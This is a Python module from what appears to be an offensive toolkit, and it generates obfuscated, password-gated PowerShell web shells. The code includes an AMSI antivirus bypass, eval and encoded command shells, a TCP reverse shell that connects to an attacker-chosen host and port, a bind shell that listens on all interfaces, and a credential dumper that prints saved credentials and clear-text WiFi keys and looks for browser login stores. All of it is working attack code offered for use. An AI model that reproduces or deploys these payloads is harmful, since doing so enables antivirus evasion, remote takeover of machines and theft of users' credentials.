"""
PowerShell Generator Module

Generates obfuscated PowerShell shells for Windows systems.
Includes AMSI bypass, obfuscation, and credential dumping capabilities.
"""

import base64
import hashlib
import random

from .base_generator import BaseShellGenerator


class PowerShellGenerator(BaseShellGenerator):
    """Generate obfuscated PowerShell shells."""

    def __init__(self, password: str, obfuscation_level: int = 2):
        super().__init__(password, obfuscation_level)

    def get_language_name(self) -> str:
        return "PowerShell"

    def get_file_extension(self) -> str:
        return ".ps1"

    def _amsi_bypass(self) -> str:
        """Generate AMSI bypass code."""
        if self.obfuscation_level >= 2:
            return """
# AMSI Bypass
$a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
$b=$a.GetField('amsiInitFailed','NonPublic,Static')
$b.SetValue($null,$true)
"""
        return ""

    def generate_basic_shell(self) -> str:
        """Generate basic PowerShell command execution shell."""
        pass_hash = hashlib.md5(self.password.encode()).hexdigest()
        amsi = self._amsi_bypass()

        shell = f"""# PowerShell Command Execution Shell
param([string]$Password, [string]$Command)

{amsi}

$hash = [System.BitConverter]::ToString([System.Security.Cryptography.MD5]::Create().ComputeHash([System.Text.Encoding]::UTF8.GetBytes($Password))).Replace('-','').ToLower()

if ($hash -ne "{pass_hash}") {{
    Write-Error "Unauthorized"
    exit 1
}}

if ($Command) {{
    Invoke-Expression $Command
}}
"""
        return shell

    def generate_stealth_shell(self) -> str:
        """Generate stealthier PowerShell shell with encoding."""
        pass_hash = hashlib.sha256(self.password.encode()).hexdigest()
        amsi = self._amsi_bypass()

        shell = f"""# PowerShell Stealth Shell
param([string]$p, [string]$c)

{amsi}

$h = [System.Security.Cryptography.SHA256]::Create()
$ph = [System.BitConverter]::ToString($h.ComputeHash([System.Text.Encoding]::UTF8.GetBytes($p))).Replace('-','').ToLower()

if ($ph -ne "{pass_hash}") {{ exit 1 }}

$d = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($c))
$r = Invoke-Expression $d 2>&1 | Out-String
[System.Convert]::ToBase64String([System.Text.Encoding]::UTF8.GetBytes($r))
"""
        return shell

    def generate_advanced_shell(self) -> str:
        """Generate advanced PowerShell reverse shell."""
        pass_hash = hashlib.sha256(self.password.encode()).hexdigest()
        amsi = self._amsi_bypass()

        shell = f"""# PowerShell Reverse Shell
param([string]$Password, [string]$Target, [int]$Port=4444)

{amsi}

$hash = [System.BitConverter]::ToString([System.Security.Cryptography.SHA256]::Create().ComputeHash([System.Text.Encoding]::UTF8.GetBytes($Password))).Replace('-','').ToLower()

if ($hash -ne "{pass_hash}") {{ exit 1 }}

try {{
    $client = New-Object System.Net.Sockets.TCPClient($Target, $Port)
    $stream = $client.GetStream()
    $writer = New-Object System.IO.StreamWriter($stream)
    $reader = New-Object System.IO.StreamReader($stream)
    $writer.AutoFlush = $true

    $buffer = New-Object System.Byte[] 1024

    while($client.Connected) {{
        while($stream.DataAvailable) {{
            $read = $reader.ReadLine()
            if($read -eq "exit") {{ break }}
            try {{
                $output = Invoke-Expression $read 2>&1 | Out-String
                $writer.WriteLine($output)
            }} catch {{
                $writer.WriteLine($_.Exception.Message)
            }}
        }}
    }}

    $client.Close()
}} catch {{
    Write-Error $_.Exception.Message
}}
"""
        return shell

    def generate_eval_shell(self) -> str:
        """Generate eval-based PowerShell shell."""
        pass_hash = hashlib.md5(self.password.encode()).hexdigest()
        amsi = self._amsi_bypass()

        shell = f"""# PowerShell Eval Shell
param([string]$p, [string]$c)

{amsi}

$h = [System.BitConverter]::ToString([System.Security.Cryptography.MD5]::Create().ComputeHash([System.Text.Encoding]::UTF8.GetBytes($p))).Replace('-','').ToLower()
if ($h -eq "{pass_hash}") {{ Invoke-Expression $c }}
"""
        return shell

    def generate_oneliner(self) -> str:
        """Generate a one-liner PowerShell shell."""
        pass_hash = hashlib.md5(self.password.encode()).hexdigest()

        return f"""param($p,$c);if(([System.BitConverter]::ToString([System.Security.Cryptography.MD5]::Create().ComputeHash([System.Text.Encoding]::UTF8.GetBytes($p))).Replace('-','').ToLower())-eq"{pass_hash}"){{iex $c}}"""

    def generate_bind_shell(self, port: int = 4444) -> str:
        """Generate PowerShell bind shell."""
        pass_hash = hashlib.sha256(self.password.encode()).hexdigest()
        amsi = self._amsi_bypass()

        shell = f"""# PowerShell Bind Shell
param([string]$Password, [int]$Port={port})

{amsi}

$hash = [System.BitConverter]::ToString([System.Security.Cryptography.SHA256]::Create().ComputeHash([System.Text.Encoding]::UTF8.GetBytes($Password))).Replace('-','').ToLower()

if ($hash -ne "{pass_hash}") {{ exit 1 }}

$listener = New-Object System.Net.Sockets.TcpListener([System.Net.IPAddress]::Any, $Port)
$listener.Start()

Write-Host "[+] Listening on port $Port"

while($true) {{
    $client = $listener.AcceptTcpClient()
    $stream = $client.GetStream()
    $writer = New-Object System.IO.StreamWriter($stream)
    $reader = New-Object System.IO.StreamReader($stream)
    $writer.AutoFlush = $true

    $writer.WriteLine("PS " + (Get-Location).Path + "> ")

    while($client.Connected) {{
        $cmd = $reader.ReadLine()
        if($cmd -eq "exit") {{ break }}

        try {{
            $output = Invoke-Expression $cmd 2>&1 | Out-String
            $writer.WriteLine($output)
        }} catch {{
            $writer.WriteLine($_.Exception.Message)
        }}

        $writer.WriteLine("PS " + (Get-Location).Path + "> ")
    }}

    $client.Close()
}}
"""
        return shell

    def generate_credential_dumper(self) -> str:
        """Generate PowerShell script to dump credentials."""
        pass_hash = hashlib.sha256(self.password.encode()).hexdigest()
        amsi = self._amsi_bypass()

        shell = f"""# PowerShell Credential Dumper
param([string]$Password)

{amsi}

$hash = [System.BitConverter]::ToString([System.Security.Cryptography.SHA256]::Create().ComputeHash([System.Text.Encoding]::UTF8.GetBytes($Password))).Replace('-','').ToLower()

if ($hash -ne "{pass_hash}") {{ exit 1 }}

# Dump saved credentials
Write-Host "[+] Enumerating saved credentials..."
cmdkey /list

# Dump WiFi passwords
Write-Host "`n[+] Dumping WiFi passwords..."
$wlans = (netsh wlan show profiles) | Select-String "All User Profile" | ForEach-Object {{$_ -replace ".*: "}}
foreach($wlan in $wlans) {{
    $password = (netsh wlan show profile name=$wlan key=clear) | Select-String "Key Content" | ForEach-Object {{$_ -replace ".*: "}}
    Write-Host "$wlan : $password"
}}

# Dump browser credentials (if accessible)
Write-Host "`n[+] Checking browser credential stores..."
if(Test-Path "$env:LOCALAPPDATA\\Google\\Chrome\\User Data\\Default\\Login Data") {{
    Write-Host "Chrome Login Data found"
}}
if(Test-Path "$env:APPDATA\\Mozilla\\Firefox\\Profiles") {{
    Write-Host "Firefox profiles found"
}}
"""
        return shell
